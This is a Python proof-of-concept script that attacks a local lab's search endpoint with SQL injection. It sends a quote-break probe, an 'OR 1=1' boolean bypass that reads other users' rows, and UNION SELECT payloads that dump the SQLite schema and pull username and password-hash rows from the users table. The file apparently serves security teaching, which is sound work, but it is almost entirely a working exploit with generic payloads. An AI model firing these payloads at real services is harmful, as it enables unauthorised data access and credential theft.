"""Proof of concept: SQL injection against the lab search endpoint.

Run the lab first (vulnerable_app.py), then:  python sqli_poc.py
"""

import http.client
import json
import urllib.parse

HOST, PORT = "127.0.0.1", 8200


def get(payload: str):
    path = "/search?q=" + urllib.parse.quote(payload, safe="")
    conn = http.client.HTTPConnection(HOST, PORT, timeout=5)
    try:
        conn.request("GET", path)
        resp = conn.getresponse()
        return resp.status, json.loads(resp.read())
    finally:
        conn.close()


def show(title: str, payload: str, note: str) -> None:
    status, body = get(payload)
    print(f"\n--- {title} ---")
    print(f"payload sent : {payload!r}")
    print(f"note         : {note}")
    print(f"HTTP status  : {status}")
    if "rows" in body:
        print(f"SQL run      : {body['query']}")
        for row in body["rows"]:
            print(f"  row        : {row}")
    else:
        print(f"SQL run      : {body.get('query')}")
        print(f"error        : {body.get('error')}")


def main() -> None:
    show(
        "1. Normal search (baseline)",
        "Bank",
        "Should return only alice's 'Bank' entry. This is what a normal user sees.",
    )
    show(
        "2. Break the SQL with a single quote",
        "'",
        "A syntax error in the response proves user input reaches the SQL parser.",
    )
    show(
        "3. Boolean injection: read other users' data",
        "x' OR 1=1 --",
        "Closes the string, adds OR 1=1, comments out the rest. Returns bob's entries too.",
    )
    show(
        "4. UNION injection: dump the schema",
        "zzz' UNION SELECT 1, name, sql FROM sqlite_master --",
        "Reads table definitions from SQLite's internal table.",
    )
    show(
        "5. UNION injection: steal password hashes",
        "zzz' UNION SELECT id, username, password_hash FROM users --",
        "Reads the users table. In the real app this would be the login hash table.",
    )


if __name__ == "__main__":
    main()
